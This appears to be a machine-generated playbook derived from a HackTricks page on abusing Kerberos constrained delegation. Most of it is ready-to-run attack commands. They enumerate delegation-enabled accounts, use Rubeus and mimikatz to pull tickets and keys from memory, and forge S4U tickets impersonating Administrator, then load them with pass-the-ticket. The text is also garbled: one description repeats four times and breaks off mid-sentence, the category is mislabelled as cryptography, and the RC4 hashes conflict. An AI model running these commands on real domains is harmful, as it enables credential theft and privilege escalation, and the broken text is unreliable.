# Constrained Delegation

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-73A50C7E7625D132`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/constrained-delegation.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/constrained-delegation.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** Unknown
**Difficulty:** 

## Description

Using this a Domain admin can allow a computer to impersonate a user or computer against a service of a machine. Service for User to self (_S4U2self_): If a service account has a _userAccountControl_ value containing TRUSTED\_TO\_AUTH\_FOR\_DELEGATION.aspx) (T2A4D), then it can obtain a TGS for itself (the service) on behalf of any other user. Service for User to Proxy(_S4U2proxy_): A service account could obtain a TGS on behalf any user to the service set in msDS-AllowedToDelegateTo. To do so, it first need a TGS from that user to itself, but it can use S4U2self to obtain that TGS before requesting the other one. Note: If a user is marked as ‘_Account is sensitive and cannot be delegated_ ’

## Concept

Using this a Domain admin can allow a computer to impersonate a user or computer against a service of a machine. Service for User to self (_S4U2self_): If a service account has a _userAccountControl_ value containing TRUSTED\_TO\_AUTH\_FOR\_DELEGATION.aspx) (T2A4D), then it can obtain a TGS for itself (the service) on behalf of any other user. Service for User to Proxy(_S4U2proxy_): A service account could obtain a TGS on behalf any user to the service set in msDS-AllowedToDelegateTo. To do so, it first need a TGS from that user to itself, but it can use S4U2self to obtain that TGS before requesting the other one. Note: If a user is marked as ‘_Account is sensitive and cannot be delegated_ ’

## Objective

Reproduce the documented solution for Constrained Delegation and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Constrained Delegation
- Constrained Delegation (command 2)
- Constrained Delegation (command 3)

## Phases

### analysis: Constrained Delegation

Using this a Domain admin can allow a computer to impersonate a user or computer against a service of a machine. Service for User to self (_S4U2self_): If a service account has a _userAccountControl_ value containing TRUSTED\_TO\_AUTH\_FOR\_DELEGATION.aspx) (T2A4D), then it can obtain a TGS for itself (the service) on behalf of any other user. Service for User to Proxy(_S4U2proxy_): A service account could obtain a TGS on behalf any user to the service set in msDS-AllowedToDelegateTo. To do so,

```bash
# Powerview
Get-DomainUser -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto

#ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(msds-allowedtodelegateto=*))" --attributes cn,dnshostname,samaccountname,msds-allowedtodelegateto --json
```

### analysis: Constrained Delegation (command 2)

Using this a Domain admin can allow a computer to impersonate a user or computer against a service of a machine. Service for User to self (_S4U2self_): If a service account has a _userAccountControl_ value containing TRUSTED\_TO\_AUTH\_FOR\_DELEGATION.aspx) (T2A4D), then it can obtain a TGS for itself (the service) on behalf of any other user. Service for User to Proxy(_S4U2proxy_): A service account could obtain a TGS on behalf any user to the service set in msDS-AllowedToDelegateTo. To do so,

```bash
# The first step is to get a TGT of the service that can impersonate others
## If you are SYSTEM in the server, you might take it from memory
.\Rubeus.exe triage
.\Rubeus.exe dump /luid:0x3e4 /service:krbtgt /nowrap

# If you are SYSTEM, you might get the AES key or the RC4 hash from memory and request one
## Get AES/RC4 with mimikatz
mimikatz sekurlsa::ekeys

## Request with aes
tgt::ask /user:dcorp-adminsrv$ /domain:dollarcorp.moneycorp.local /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05 /opsec /nowrap

# Request with RC4
tgt::ask /user:dcorp-adminsrv$ /domain:dollarcorp.moneycorp.local /rc4:8c6264140d5ae7d03f7f2a53088a291d
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /rc4:cc098f204c5887eaa8253e7c2749156f /outfile:TGT_websvc.kirbi
```

### analysis: Constrained Delegation (command 3)

Using this a Domain admin can allow a computer to impersonate a user or computer against a service of a machine. Service for User to self (_S4U2self_): If a service account has a _userAccountControl_ value containing TRUSTED\_TO\_AUTH\_FOR\_DELEGATION.aspx) (T2A4D), then it can obtain a TGS for itself (the service) on behalf of any other user. Service for User to Proxy(_S4U2proxy_): A service account could obtain a TGS on behalf any user to the service set in msDS-AllowedToDelegateTo. To do so,

```bash
#Obtain a TGS of the Administrator user to self
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /impersonateuser:Administrator /outfile:TGS_administrator

#Obtain service TGS impersonating Administrator (CIFS)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /outfile:TGS_administrator_CIFS

#Impersonate Administrator on different service (HOST)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:HOST /outfile:TGS_administrator_HOST

# Get S4U TGS + Service impersonated ticket in 1 cmd (instead of 2)
.\Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /user:dcorp-adminsrv$ /ticket:TGT_websvc.kirbi /nowrap

#Load ticket in memory
.\Rubeus.exe ptt /ticket:TGS_administrator_CIFS_HOST-dcorp-mssql.dollarcorp.moneycorp.local
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/constrained-delegation.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/constrained-delegation.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
